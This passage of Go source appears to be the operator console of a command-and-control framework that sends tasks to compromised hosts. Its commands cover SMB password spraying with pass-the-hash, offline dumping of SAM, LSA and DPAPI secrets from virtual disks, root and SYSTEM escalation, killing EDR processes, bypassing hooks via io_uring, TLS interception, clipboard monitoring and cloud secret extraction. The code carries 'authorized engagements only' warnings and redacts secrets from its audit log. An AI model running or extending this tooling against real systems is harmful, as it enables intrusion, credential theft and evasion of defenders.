			fmt.Printf("  %se.g.  netshare-search 10.0.0.5 svc_backup -env --pattern *.kdbx%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %s      netshare-search 10.0.0.5 admin aad3b...:nthash --action shares%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %sSecret stays off the wire cleartext (mesh is encrypted) and out of the audit log; -env reads $RD_SMB_CRED.%s\n", tui.Gray, tui.Reset)
			return
		}
		// -env sources the credential from the environment so it never lands in
		// shell history or on the argv line.
		if args[2] == "-env" {
			secret := os.Getenv("RD_SMB_CRED")
			if secret == "" {
				fmt.Println(tui.Err("RD_SMB_CRED not set (needed for -env)"))
				return
			}
			args[2] = secret
		}
		nsCmd := "netshare-search " + strings.Join(args, " ")
		// Redact the credential (3rd token) before it touches the audit log.
		redacted := append([]string(nil), args...)
		redacted[2] = "***"
		if auditLog != nil {
			auditLog.Log(audit.EventCommandSent, peer, "netshare-search "+strings.Join(redacted, " "), "")
		}
		fmt.Printf("  %s⟳%s Searching SMB shares on %s%s%s from %s...\n", tui.Yellow, tui.Reset, tui.Cyan, args[0], tui.Reset, tui.Peer(peer))
		cmdID, err := client.Send("send", peer, nsCmd)
		if err != nil {
			fmt.Println(tui.Err(err.Error()))
			return
		}
		if cmdID == "" {
			return
		}
		resp, err := client.WaitAsync(cmdID, 120*time.Second)
		if err != nil {
			if err.Error() == "timeout" {
				fmt.Printf("  %s[%s]%s Search sent. Results will appear asynchronously.\n", tui.Gray, cmdID, tui.Reset)
			} else {
				fmt.Println(tui.Err(err.Error()))
			}
			return
		}
		printNetshareResults(resp)

	case "vmloot":
		mu.RLock()
		peer := selectedPeer
		mu.RUnlock()

		if peer == "" {
			fmt.Println(tui.Warn("No peer selected. Use " + tui.Cmd("use <peerID>") + tui.Yellow + " first"))
			return
		}
		if len(args) < 1 {
			fmt.Printf("  %sUsage:%s vmloot %s<find|ls|extract|secrets> ...%s\n", tui.Yellow, tui.Reset, tui.Dim, tui.Reset)
			fmt.Printf("  %s  find <host> [--user U --secret S --domain D] [--share S] [--pattern GLOB] [--via P]%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %s  ls|secrets|extract <disk> ...   <disk>= local path OR smb://HOST/SHARE/path.vhdx%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %s  --secret accepts plaintext | 32-hex NT hash (PtH) | LM:NT | -env ($RD_SMB_CRED)%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %sReads virtual disks NO-MOUNT (no qemu-nbd/root) and dumps SAM/LSA/DCC2+DPAPI OFFLINE — never touches the guest OS/EDR.%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %s⚠ NTDS.dit + memory snapshots are rest-gaps: use `vmloot extract` then process offline. Authorized engagements only.%s\n", tui.Yellow, tui.Reset)
			return
		}
		// Redact the --secret value before it touches the audit log, and let
		// `--secret -env` source the credential from $RD_SMB_CRED (off argv).
		redacted := append([]string(nil), args...)
		for i := 0; i+1 < len(args); i++ {
			if args[i] == "--secret" {
				if args[i+1] == "-env" {
					secret := os.Getenv("RD_SMB_CRED")
					if secret == "" {
						fmt.Println(tui.Err("RD_SMB_CRED not set (needed for --secret -env)"))
						return
					}
					args[i+1] = secret
				}
				redacted[i+1] = "***"
			}
		}
		vmCmd := "vmloot " + strings.Join(args, " ")
		if auditLog != nil {
			auditLog.Log(audit.EventCommandSent, peer, "vmloot "+strings.Join(redacted, " "), "")
		}
		fmt.Printf("  %s⟳%s vmloot %s%s%s (no-mount, offline) via %s...\n", tui.Yellow, tui.Reset, tui.Cyan, args[0], tui.Reset, tui.Peer(peer))
		cmdID, err := client.Send("send", peer, vmCmd)
		if err != nil {
			fmt.Println(tui.Err(err.Error()))
			return
		}
		if cmdID == "" {
			return
		}
		resp, err := client.WaitAsync(cmdID, 300*time.Second)
		if err != nil {
			if err.Error() == "timeout" {
				fmt.Printf("  %s[%s]%s Sent. Results will appear asynchronously.\n", tui.Gray, cmdID, tui.Reset)
			} else {
				fmt.Println(tui.Err(err.Error()))
			}
			return
		}
		printJSONResult(resp)

	case "smb":
		// Stateful SMB client (smbclient-style). Session verbs and op verbs are
		// handled in smbrepl.go; a peer target relays `smb …` to the rascal,
		// while the __controller__ sentinel dials directly via pkg/lateral.
		dispatchSMB(args)

	case "spray":
		mu.RLock()
		peer := selectedPeer
		mu.RUnlock()

		if peer == "" {
			fmt.Println(tui.Warn("No peer selected. Use " + tui.Cmd("use <peerID>") + tui.Yellow + " first"))
			return
		}
		if len(args) < 3 {
			fmt.Printf("  %sUsage:%s spray %s<host,host,...> <user,user,...> <pass|nthash|-env> [flags]%s\n", tui.Yellow, tui.Reset, tui.Dim, tui.Reset)
			fmt.Printf("  %s      --domain D  --port 445  --protocol smb  --jitter-min 500  --jitter-max 2000%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %s      --lockout-safe (abort on 1st lockout)  --max-lockouts N  --dry-run (plan only, no auth)%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %se.g.  spray 10.0.0.5,10.0.0.6 alice,bob,svc_sql -env --domain CORP --lockout-safe%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %sSprays ONE secret across MANY accounts; -env reads $RD_SPRAY_PASSWORD (off argv/audit). Aborts on lockout.%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %s⚠ high-detection: each failed attempt is Windows Security 4625 (DC 4771/4776). Authorized engagements only.%s\n", tui.Yellow, tui.Reset)
			return
		}
		// -env sources the candidate password from the environment so it never
		// lands in shell history or on the argv line.
		if args[2] == "-env" {
			secret := os.Getenv("RD_SPRAY_PASSWORD")
			if secret == "" {
				fmt.Println(tui.Err("RD_SPRAY_PASSWORD not set (needed for -env)"))
				return
			}
			args[2] = secret
		}
		sprayCmd := "spray " + strings.Join(args, " ")
		// Redact the secret (3rd token) before it touches the audit log.
		redacted := append([]string(nil), args...)
		redacted[2] = "***"
		if auditLog != nil {
			auditLog.Log(audit.EventCommandSent, peer, "spray "+strings.Join(redacted, " "), "")
		}
		fmt.Printf("  %s⟳%s Spraying %s%d%s account(s) from %s (lockout-aware)...\n", tui.Yellow, tui.Reset, tui.Cyan, len(recon.SplitList(args[1])), tui.Reset, tui.Peer(peer))
		cmdID, err := client.Send("send", peer, sprayCmd)
		if err != nil {
			fmt.Println(tui.Err(err.Error()))
			return
		}
		if cmdID == "" {
			return
		}
		resp, err := client.WaitAsync(cmdID, 12*time.Minute)
		if err != nil {
			if err.Error() == "timeout" {
				fmt.Printf("  %s[%s]%s Spray sent. Results will appear asynchronously.\n", tui.Gray, cmdID, tui.Reset)
			} else {
				fmt.Println(tui.Err(err.Error()))
			}
			return
		}
		printSprayResults(resp)

	case "dpapi":
		// Controller-local, OFFLINE DPAPI decryptor — NOT a peer command. Operates
		// on artifacts the harvest `dpapi` collector exfiltrated; no mesh traffic.
		runDPAPI(args)

	case "loginclone":
		// Controller-local login page cloner — NOT a peer command. Drives headless
		// Chrome from this host (or the mesh SOCKS exit), engagement-gated.
		runLoginClone(args)

	case "recon":
		mu.RLock()
		peer := selectedPeer
		mu.RUnlock()

		if peer == "" {
			fmt.Println(tui.Warn("No peer selected. Use " + tui.Cmd("use <peerID>") + tui.Yellow + " first"))
			return
		}
		if len(args) < 4 || !strings.EqualFold(args[0], "smb") {
			fmt.Printf("  %sUsage:%s recon smb %s<host,host,...> <user> <pass|nthash|-env> [flags]%s\n", tui.Yellow, tui.Reset, tui.Dim, tui.Reset)
			fmt.Printf("  %s      --domain D  --port 445  --no-shares  --no-local%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %se.g.  recon smb 10.0.0.5,10.0.0.6 svc_backup -env --domain CORP%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %sChains signing→auth→shares→risk verdict per host (+ local AV/EDR posture). -env reads $RD_SMB_CRED.%s\n", tui.Gray, tui.Reset)
			return
		}
		// -env sources the credential from the environment (secret is the 4th
		// token: "smb <targets> <user> <secret>").
		if args[3] == "-env" {
			secret := os.Getenv("RD_SMB_CRED")
			if secret == "" {
				fmt.Println(tui.Err("RD_SMB_CRED not set (needed for -env)"))
				return
			}
			args[3] = secret
		}
		reconCmd := "recon " + strings.Join(args, " ")
		// Redact the secret (4th token) before it touches the audit log.
		redacted := append([]string(nil), args...)
		redacted[3] = "***"
		if auditLog != nil {
			auditLog.Log(audit.EventCommandSent, peer, "recon "+strings.Join(redacted, " "), "")
		}
		fmt.Printf("  %s⟳%s Recon of %s%d%s target(s) from %s (signing→auth→shares→verdict)...\n", tui.Yellow, tui.Reset, tui.Cyan, len(recon.SplitList(args[1])), tui.Reset, tui.Peer(peer))
		cmdID, err := client.Send("send", peer, reconCmd)
		if err != nil {
			fmt.Println(tui.Err(err.Error()))
			return
		}
		if cmdID == "" {
			return
		}
		resp, err := client.WaitAsync(cmdID, 6*time.Minute)
		if err != nil {
			if err.Error() == "timeout" {
				fmt.Printf("  %s[%s]%s Recon sent. Results will appear asynchronously.\n", tui.Gray, cmdID, tui.Reset)
			} else {
				fmt.Println(tui.Err(err.Error()))
			}
			return
		}
		printReconResults(resp)

	case "netintel":
		mu.RLock()
		peer := selectedPeer
		mu.RUnlock()

		if peer == "" {
			fmt.Println(tui.Warn("No peer selected. Use " + tui.Cmd("use <peerID>") + tui.Yellow + " first"))
			return
		}
		// The capture is receive-only (zero probes sent) but needs CAP_NET_RAW
		// and only works on a Linux rascal — surface that up front.
		fmt.Println(tui.Warn("Passive capture: zero packets sent, but needs Linux + CAP_NET_RAW on the rascal."))
		// Derive the wait window from --duration (default 35s) plus headroom so
		// the report prints inline instead of falling back to async.
		waitSecs := 35
		for i, a := range args {
			if a == "--duration" && i+1 < len(args) {
				if s, e := strconv.Atoi(args[i+1]); e == nil && s > 0 {
					waitSecs = s
				}
			}
		}
		netCmd := strings.TrimSpace("netintel " + strings.Join(args, " "))
		if auditLog != nil {
			auditLog.Log(audit.EventCommandSent, peer, "netintel", "opts="+strings.Join(args, ","))
		}
		fmt.Printf("  %s⟳%s Passive network intel on %s (~%ds listen)...\n", tui.Yellow, tui.Reset, tui.Peer(peer), waitSecs)
		cmdID, err := client.Send("send", peer, netCmd)
		if err != nil {
			fmt.Println(tui.Err(err.Error()))
			return
		}
		if cmdID == "" {
			return
		}
		// TWO THINGS, BOTH NEEDED. Registering names the peer and the command
		// line; an unregistered dispatch would reach complete() with neither, so
		// result-driven hooks could not recognise netintel or name an observer.
		// But WaitAsync hands the response to its own waiter and never to the
		// async channel, so complete() is only reached by the settle call below.
		// Without both, a REPL result is invisible to every result-driven hook —
		// which is why automatic loot collection has never seen one.
		commandQueue.register(cmdID, netCmd, peer, "repl")
		resp, err := client.WaitAsync(cmdID, time.Duration(waitSecs+20)*time.Second)
		commandQueue.settle(cmdID, resp, err)
		if err != nil {
			if err.Error() == "timeout" {
				fmt.Printf("  %s[%s]%s netintel sent. Report will appear asynchronously.\n", tui.Gray, cmdID, tui.Reset)
			} else {
				fmt.Println(tui.Err(err.Error()))
			}
			return
		}
		if resp != "" {
			fmt.Println(resp)
		}

	case "ringreaper":
		mu.RLock()
		peer := selectedPeer
		mu.RUnlock()

		if peer == "" {
			fmt.Println(tui.Warn("No peer selected. Use " + tui.Cmd("use <peerID>") + tui.Yellow + " first"))
			return
		}
		if len(args) < 1 {
			fmt.Printf("  %sUsage:%s ringreaper %s<get|put|users|ss|ps|privesc|killbpf> [args]%s\n", tui.Yellow, tui.Reset, tui.Gray, tui.Reset)
			fmt.Printf("  %sget%s <path> [max] · %sput%s <path> <b64> · %susers%s · %sss%s · %sps%s · %sprivesc%s · %skillbpf%s [--force]\n",
				tui.Cyan, tui.Reset, tui.Cyan, tui.Reset, tui.Cyan, tui.Reset, tui.Cyan, tui.Reset, tui.Cyan, tui.Reset, tui.Cyan, tui.Reset, tui.Cyan, tui.Reset)
			fmt.Println(tui.Gray + "  Data plane runs through io_uring (bypasses hooked read/openat/statx). Linux 5.1+; needs io_uring enabled." + tui.Reset)
			return
		}
		sub := strings.ToLower(args[0])
		if sub == "killbpf" {
			hasForce := false
			for _, a := range args[1:] {
				if a == "--force" {
					hasForce = true
				}
			}
			if hasForce {
				fmt.Println(tui.Warn("killbpf --force will SIGKILL matched EDR/tracer processes on the target (⚠ loud, blast-radius). Enumeration-only without --force."))
			}
		}
		rrCmd := strings.TrimSpace("ringreaper " + strings.Join(args, " "))
		if auditLog != nil {
			auditLog.Log(audit.EventCommandSent, peer, "ringreaper", "sub="+sub)
		}
		cmdID, err := client.Send("send", peer, rrCmd)
		if err != nil {
			fmt.Println(tui.Err(err.Error()))
			return
		}
		if cmdID == "" {
			return
		}
		resp, err := client.WaitAsync(cmdID, 60*time.Second)
		if err != nil {
			if err.Error() == "timeout" {
				fmt.Printf("  %s[%s]%s ringreaper sent. Result will appear asynchronously.\n", tui.Gray, cmdID, tui.Reset)
			} else {
				fmt.Println(tui.Err(err.Error()))
			}
			return
		}
		if resp != "" {
			fmt.Println(resp)
		}

	case "privesc":
		mu.RLock()
		peer := selectedPeer
		mu.RUnlock()

		if peer == "" {
			fmt.Println(tui.Warn("No peer selected. Use " + tui.Cmd("use <peerID>") + tui.Yellow + " first"))
			return
		}
		if len(args) < 1 {
			fmt.Printf("  %sUsage:%s privesc %s<scan|exploit> [args]%s\n", tui.Yellow, tui.Reset, tui.Gray, tui.Reset)
			fmt.Printf("  %sscan%s [--json] [--category <c>] [--max <n>]   enumerate local escalation vectors (read-only)\n", tui.Cyan, tui.Reset)
			fmt.Printf("  %sexploit%s <id> [--cmd '<command>']            run a runnable vector as root (default: id)\n", tui.Cyan, tui.Reset)
			fmt.Println(tui.Gray + "  Linux only. scan is read-only; exploit drives SUID/sudo/capability GTFOBins vectors only — CVE PoCs are reported, not shipped." + tui.Reset)
			return
		}
		sub := strings.ToLower(args[0])
		if sub == "exploit" {
			fmt.Println(tui.Warn("privesc exploit runs a command as ROOT via a SUID/sudo/capability vector on the target — a deliberate, loud escalation step. Only the reported runnable vectors work."))
		}
		prCmd := strings.TrimSpace("privesc " + strings.Join(args, " "))
		if auditLog != nil {
			auditLog.Log(audit.EventCommandSent, peer, "privesc", "sub="+sub)
		}
		cmdID, err := client.Send("send", peer, prCmd)
		if err != nil {
			fmt.Println(tui.Err(err.Error()))
			return
		}
		if cmdID == "" {
			return
		}
		resp, err := client.WaitAsync(cmdID, 60*time.Second)
		if err != nil {
			if err.Error() == "timeout" {
				fmt.Printf("  %s[%s]%s privesc sent. Result will appear asynchronously.\n", tui.Gray, cmdID, tui.Reset)
			} else {
				fmt.Println(tui.Err(err.Error()))
			}
			return
		}
		if resp != "" {
			fmt.Println(resp)
		}

	case "dllhunt":
		mu.RLock()
		peer := selectedPeer
		mu.RUnlock()

		if peer == "" {
			fmt.Println(tui.Warn("No peer selected. Use " + tui.Cmd("use <peerID>") + tui.Yellow + " first"))
			return
		}
		verify := false
		scoped := false
		for _, a := range args {
			la := strings.ToLower(a)
			if la == "--verify-load" || la == "-verify-load" {
				verify = true
			}
			if la == "--scope" {
				scoped = true
			}
		}
		// Read-only by default, and the ONE flag that writes says so before it
		// runs rather than in a doc the operator reads afterwards.
		if verify {
			fmt.Println(tui.Warn("dllhunt --verify-load WRITES a probe DLL into each candidate " +
				"directory, asks the real Windows loader to resolve the name, then removes it " +
				"and restores anything it displaced. Nothing is executed (the load is " +
				"LOAD_LIBRARY_AS_DATAFILE: no DllMain, no imports), but files are created on a " +
				"live host."))
			if !scoped {
				fmt.Println(tui.Warn("No --scope given: the probe may write into EVERY candidate " +
					"directory it finds. Pass --scope <dir>[,<dir>] to constrain it."))
			}
		}
		dhCmd := strings.TrimSpace("dllhunt " + strings.Join(args, " "))
		if auditLog != nil {
			detail := "readonly"
			if verify {
				detail = "verify-load"
			}
			auditLog.Log(audit.EventCommandSent, peer, "dllhunt", detail)
		}
		cmdID, err := client.Send("send", peer, dhCmd)
		if err != nil {
			fmt.Println(tui.Err(err.Error()))
			return
		}
		if cmdID == "" {
			return
		}
		// A full sweep parses thousands of PE headers and queries a DACL per
		// directory, so the wait is longer than the usual 60s.
		resp, err := client.WaitAsync(cmdID, 180*time.Second)
		if err != nil {
			if err.Error() == "timeout" {
				fmt.Printf("  %s[%s]%s dllhunt sent. Result will appear asynchronously.\n", tui.Gray, cmdID, tui.Reset)
			} else {
				fmt.Println(tui.Err(err.Error()))
			}
			return
		}
		if resp != "" {
			fmt.Println(resp)
		}

	case "getsystem":
		mu.RLock()
		peer := selectedPeer
		mu.RUnlock()

		if peer == "" {
			fmt.Println(tui.Warn("No peer selected. Use " + tui.Cmd("use <peerID>") + tui.Yellow + " first"))
			return
		}
		if len(args) < 1 {
			fmt.Printf("  %sUsage:%s getsystem %s<detect|selftest|run> [flags]%s\n", tui.Yellow, tui.Reset, tui.Gray, tui.Reset)
			fmt.Printf("  %sdetect%s     probe token/privileges + which method applies (default, read-only)\n", tui.Cyan, tui.Reset)
			fmt.Printf("  %sselftest%s   prove the impersonation primitive on the target host (no exploit)\n", tui.Cyan, tui.Reset)
			fmt.Printf("  %srun%s        --pipe <name> [--cmd '<command>'] [--timeout <sec>]  own the pipe and impersonate the next client\n", tui.Cyan, tui.Reset)
			fmt.Println(tui.Gray + "  Windows x64. The named-pipe IMPERSONATION half ships in-tree; the COERCION half (spooler/DCOM/EFSRPC) is operator-supplied — not built in." + tui.Reset)
			return
		}
		sub := strings.ToLower(args[0])
		if sub == "run" || sub == "exploit" {
			fmt.Println(tui.Warn("getsystem run impersonates the next client of a pipe YOU own and starts --cmd under that token. The client must come from an EXTERNAL coercion — this build does not coerce."))
		}
		gsCmd := strings.TrimSpace("getsystem " + strings.Join(args, " "))
		if auditLog != nil {
			auditLog.Log(audit.EventCommandSent, peer, "getsystem", "sub="+sub)
		}
		cmdID, err := client.Send("send", peer, gsCmd)
		if err != nil {
			fmt.Println(tui.Err(err.Error()))
			return
		}
		if cmdID == "" {
			return
		}
		resp, err := client.WaitAsync(cmdID, 90*time.Second)
		if err != nil {
			if err.Error() == "timeout" {
				fmt.Printf("  %s[%s]%s getsystem sent. Result will appear asynchronously.\n", tui.Gray, cmdID, tui.Reset)
			} else {
				fmt.Println(tui.Err(err.Error()))
			}
			return
		}
		if resp != "" {
			fmt.Println(resp)
		}

	case "intercept":
		mu.RLock()
		peer := selectedPeer
		mu.RUnlock()

		if peer == "" {
			fmt.Println(tui.Warn("No peer selected. Use " + tui.Cmd("use <peerID>") + tui.Yellow + " first"))
			return
		}
		if len(args) < 1 {
			fmt.Printf("  %sUsage:%s intercept %s<start|stop|status>%s ...\n", tui.Yellow, tui.Reset, tui.Gray, tui.Reset)
			fmt.Printf("  %s  start <lib> -- <cmd> [args...]%s   launch a process with the mesh-delivered TLS capture library preloaded\n", tui.Cyan, tui.Reset)
			fmt.Printf("  %s  stop%s                             tear the capture session down · %sstatus%s  list sessions\n", tui.Cyan, tui.Reset, tui.Cyan, tui.Reset)
			fmt.Println(tui.Gray + "  Push the library first: armory push <name>  (a --format so/dylib artifact — see payloads/tlscapture)." + tui.Reset)
			fmt.Println(tui.Gray + "  Hooks TLS read/write INSIDE the process (no CA, no cert warning). Linux (fileless memfd) / macOS (dylib, SIP-limited)." + tui.Reset)
			fmt.Println(tui.Yellow + "  ⚠ Only the process you launch is captured; runtime footprint (LD_PRELOAD env, mapped lib) stays observable. Authorized use only." + tui.Reset)
			return
		}

		switch strings.ToLower(args[0]) {
		case "start":
			// intercept start <lib> -- <cmd> [args...]
			sep := -1
			for i, a := range args {
				if a == "--" {
					sep = i
					break
				}
			}
			if len(args) < 2 || sep < 0 || sep+1 >= len(args) {
				fmt.Println(tui.Err("Usage: intercept start <lib> -- <cmd> [args...]"))
				return
			}
			libID := args[1]
			target := args[sep+1:]
			if auditLog != nil {
				auditLog.Log(audit.EventCommandSent, peer, "intercept start "+libID+" -- "+strings.Join(target, " "), "")
			}
			fmt.Printf("  %s⟳%s intercept %sstart%s %s on %s ...\n", tui.Yellow, tui.Reset, tui.Cyan, tui.Reset, tui.Dim+strings.Join(target, " ")+tui.Reset, tui.Peer(peer))
			url, err := startIntercept(client, peer, libID, target)
			if err != nil {
				fmt.Println(tui.Err(err.Error()))
				return
			}
			fmt.Printf("  %s✓%s capture streaming. Open the viewer: %s%s%s\n", tui.Green, tui.Reset, tui.Cyan, url, tui.Reset)
			fmt.Println(tui.Gray + "  Edit tamper rules in the viewer — they push back down the same mesh stream." + tui.Reset)

		case "stop":
			if auditLog != nil {
				auditLog.Log(audit.EventCommandSent, peer, "intercept stop", "")
			}
			if err := stopIntercept(client, peer); err != nil {
				fmt.Println(tui.Err(err.Error()))
				return
			}
			fmt.Println(tui.Ok("intercept stopped"))

		case "status":
			cmdID, err := client.Send("send", peer, "intercept status")
			if err != nil {
				fmt.Println(tui.Err(err.Error()))
				return
			}
			if cmdID == "" {
				return
			}
			resp, err := client.WaitAsync(cmdID, 15*time.Second)
			if err != nil {
				fmt.Println(tui.Err(err.Error()))
				return
			}
			if resp != "" {
				fmt.Println(resp)
			}

		default:
			fmt.Println(tui.Err("Usage: intercept <start|stop|status> ..."))
		}

	case "proxy":
		mu.RLock()
		peer := selectedPeer
		mu.RUnlock()

		if peer == "" {
			fmt.Println(tui.Warn("No peer selected. Use " + tui.Cmd("use <peerID>") + tui.Yellow + " first"))
			return
		}
		if len(args) < 1 {
			fmt.Printf("  %sUsage:%s proxy %s<start|stop|status|ca>%s ...\n", tui.Yellow, tui.Reset, tui.Gray, tui.Reset)
			fmt.Printf("  %s  start --scope host,cidr[,…] [--port N] [--allow-decrypt] [--via PEER[,PEER…]]%s\n", tui.Cyan, tui.Reset)
			fmt.Printf("  %s  stop%s   tear down · %sstatus%s  list · %sca%s  print the CA PEM to import into the client\n", tui.Cyan, tui.Reset, tui.Cyan, tui.Reset, tui.Cyan, tui.Reset)
			fmt.Println(tui.Gray + "  Loopback forward proxy on the target; flows stream into the SAME TLS-intercept viewer as intercept." + tui.Reset)
			fmt.Println(tui.Gray + "  Default: plaintext HTTP MITM + HTTPS blind-tunnel. --allow-decrypt mints leaf certs (needs the CA imported)." + tui.Reset)
			fmt.Println(tui.Yellow + "  ⚠ Point the client's HTTP(S)_PROXY at the printed port. Out-of-scope hosts are forwarded but never captured. Authorized use only." + tui.Reset)
			return
		}

		switch strings.ToLower(args[0]) {
		case "start":
			startArgs := args[1:]
			if auditLog != nil {
				auditLog.Log(audit.EventCommandSent, peer, "proxy start "+strings.Join(startArgs, " "), "")
			}
			fmt.Printf("  %s⟳%s proxy %sstart%s on %s ...\n", tui.Yellow, tui.Reset, tui.Cyan, tui.Reset, tui.Peer(peer))
			url, err := startProxy(client, peer, startArgs)
			if err != nil {
				fmt.Println(tui.Err(err.Error()))
				return
			}
			fmt.Printf("  %s✓%s proxy launching. Open the viewer: %s%s%s\n", tui.Green, tui.Reset, tui.Cyan, url, tui.Reset)
			fmt.Println(tui.Gray + "  Watch for the 'proxy listening on …' line for the loopback port; point the client's proxy there." + tui.Reset)

		case "stop":
			if auditLog != nil {
				auditLog.Log(audit.EventCommandSent, peer, "proxy stop", "")
			}
			if err := stopProxy(client, peer); err != nil {
				fmt.Println(tui.Err(err.Error()))
				return
			}
			fmt.Println(tui.Ok("proxy stopped"))

		case "status", "ca":
			cmdID, err := client.Send("send", peer, "proxy "+strings.ToLower(args[0]))
			if err != nil {
				fmt.Println(tui.Err(err.Error()))
				return
			}
			if cmdID == "" {
				return
			}
			resp, err := client.WaitAsync(cmdID, 15*time.Second)
			if err != nil {
				fmt.Println(tui.Err(err.Error()))
				return
			}
			if resp != "" {
				fmt.Println(resp)
			}

		default:
			fmt.Println(tui.Err("Usage: proxy <start|stop|status|ca> ..."))
		}

	case "clipboard":
		mu.RLock()
		peer := selectedPeer
		mu.RUnlock()

		if peer == "" {
			fmt.Println(tui.Warn("No peer selected. Use " + tui.Cmd("use <peerID>") + tui.Yellow + " first"))
			return
		}
		sub := "get"
		if len(args) > 0 {
			sub = strings.ToLower(args[0])
		}
		switch sub {
		case "get", "read", "once":
			cmdID, err := client.Send("send", peer, "clipboard get")
			if err != nil {
				fmt.Println(tui.Err(err.Error()))
				return
			}
			if auditLog != nil {
				auditLog.Log(audit.EventCommandSent, peer, "clipboard get", "")
			}
			out, err := client.WaitAsync(cmdID, 15*time.Second)
			if err != nil {
				fmt.Println(tui.Err(err.Error()))
				return
			}
			fmt.Println(out)

		case "monitor", "watch":
			line := "clipboard " + strings.Join(args, " ")
			cmdID, err := client.Send("send", peer, line)
			if err != nil {
				fmt.Println(tui.Err(err.Error()))
				return
			}
			if auditLog != nil {
				auditLog.Log(audit.EventCommandSent, peer, line, "")
			}
			out, err := client.WaitAsync(cmdID, 15*time.Second)
			if err != nil {
				fmt.Println(tui.Err(err.Error()))
				return
			}
			fmt.Println(tui.Ok(out))
			fmt.Println(tui.Gray + "  Live changes stream to the graph UI (peer card ▸ Clipboard feed); run " + tui.Reset + tui.Cmd("clipboard stop") + tui.Gray + " to end." + tui.Reset)
			fmt.Println(tui.Yellow + "  ⚠ Reading the clipboard is a normal user-context op; on Linux it needs xclip/xsel/wl-paste on PATH. Authorized use only." + tui.Reset)

		case "stop":
			cmdID, err := client.Send("send", peer, "clipboard stop")
			if err != nil {
				fmt.Println(tui.Err(err.Error()))
				return
			}
			if auditLog != nil {
				auditLog.Log(audit.EventCommandSent, peer, "clipboard stop", "")
			}
			out, _ := client.WaitAsync(cmdID, 10*time.Second)
			fmt.Println(tui.Ok(out))

		default:
			fmt.Printf("  %sUsage:%s clipboard %s<get | monitor [interval] | stop>%s\n", tui.Yellow, tui.Reset, tui.Gray, tui.Reset)
			fmt.Println(tui.Gray + "  get      read the clipboard once (text; on Windows also CF_DIB images as base64 bmp)" + tui.Reset)
			fmt.Println(tui.Gray + "  monitor  stream every clipboard change to the operator (interval seconds, default 5)" + tui.Reset)
		}
		return

	case "logtap":
		mu.RLock()
		peer := selectedPeer
		mu.RUnlock()

		if peer == "" {
			fmt.Println(tui.Warn("No peer selected. Use " + tui.Cmd("use <peerID>") + tui.Yellow + " first"))
			return
		}
		if len(args) < 1 {
			fmt.Printf("  %sUsage:%s logtap %s<start|stop|status>%s ...\n", tui.Yellow, tui.Reset, tui.Gray, tui.Reset)
			fmt.Printf("  %s  start [uls|jrn|etw|file] [--predicate P] [--providers a,b] [--unit u] [--since S] [--path F]%s\n", tui.Cyan, tui.Reset)
			fmt.Printf("  %s  (file source: tail any log file, e.g. start file --path /var/log/dpkg.log — works on hosts with no journald/ETW)%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %s  (etw --providers: {GUID}s, curated aliases like lsa/dpapi/kerberos-client, or 'creds' for the credential set)%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  %s  stop%s   tear the collector down · %sstatus%s  session state on the target\n", tui.Cyan, tui.Reset, tui.Cyan, tui.Reset)
			fmt.Println(tui.Gray + "  Streams host telemetry (Windows ETW · macOS Unified Logging · Linux journald) to the operator." + tui.Reset)
			fmt.Println(tui.Gray + "  Watch the marked rows + Findings panel in the Log Explorer (Tools ▾ in the graph UI)." + tui.Reset)
			fmt.Println(tui.Yellow + "  ⚠ The collector exec (log/journalctl) and ETW session are observable; most ETW providers need admin. Authorized use only." + tui.Reset)
			return
		}

		switch strings.ToLower(args[0]) {
		case "start":
			req := logStartReq{Peer: peer}
			// Optional leading positional source.
			rest := args[1:]
			if len(rest) > 0 && !strings.HasPrefix(rest[0], "-") {
				req.Source = rest[0]
				rest = rest[1:]
			}
			for i := 0; i < len(rest); i++ {
				switch rest[i] {
				case "--predicate":
					if i+1 < len(rest) {
						req.Predicate = rest[i+1]
						i++
					}
				case "--providers":
					if i+1 < len(rest) {
						req.Providers = strings.Split(rest[i+1], ",")
						i++
					}
				case "--unit", "-u":
					if i+1 < len(rest) {
						req.Units = append(req.Units, rest[i+1])
						i++
					}
				case "--since":
					if i+1 < len(rest) {
						req.Since = rest[i+1]
						i++
					}
				case "--path":
					if i+1 < len(rest) {
						req.Path = rest[i+1]
						i++
					}
				}
			}
			if auditLog != nil {
				auditLog.Log(audit.EventCommandSent, peer, buildLogtapCmd(req), "")
			}
			fmt.Printf("  %s⟳%s logtap %sstart%s on %s ...\n", tui.Yellow, tui.Reset, tui.Cyan, tui.Reset, tui.Peer(peer))
			if _, err := startLogtapSession(req); err != nil {
				fmt.Println(tui.Err(err.Error()))
				return
			}
			fmt.Println(tui.Ok("collector streaming — open the Log Explorer (Tools ▾) to watch marked rows + findings"))

		case "stop":
			if auditLog != nil {
				auditLog.Log(audit.EventCommandSent, peer, "logtap stop", "")
			}
			stopLogtap(peer)
			fmt.Println(tui.Ok("logtap stopped"))

		case "status":
			cmdID, err := client.Send("send", peer, "logtap status")
			if err != nil {
				fmt.Println(tui.Err(err.Error()))
				return
			}
			if cmdID == "" {
				return
			}
			resp, err := client.WaitAsync(cmdID, 15*time.Second)
			if err != nil {
				fmt.Println(tui.Err(err.Error()))
				return
			}
			if resp != "" {
				fmt.Println(resp)
			}

		default:
			fmt.Println(tui.Err("Usage: logtap <start|stop|status> ..."))
		}

	case "cloud":
		mu.RLock()
		peer := selectedPeer
		mu.RUnlock()

		if peer == "" {
			fmt.Println(tui.Warn("No peer selected. Use " + tui.Cmd("use <peerID>") + tui.Yellow + " first"))
			return
		}
		// Pulling secret VALUES is loud — it lands in CloudTrail / Azure KeyVault
		// diagnostics / K8s audit. Surface that before sending.
		dump := false
		for _, a := range args {
			if strings.EqualFold(a, "--dump-secrets") || strings.EqualFold(a, "dump-secrets") {
				dump = true
			}
		}
		if dump {
			fmt.Println(tui.Warn("--dump-secrets: secret VALUES are read and returned — loud (CloudTrail GetSecretValue / KeyVault SecretGet / K8s get-secret audit)."))
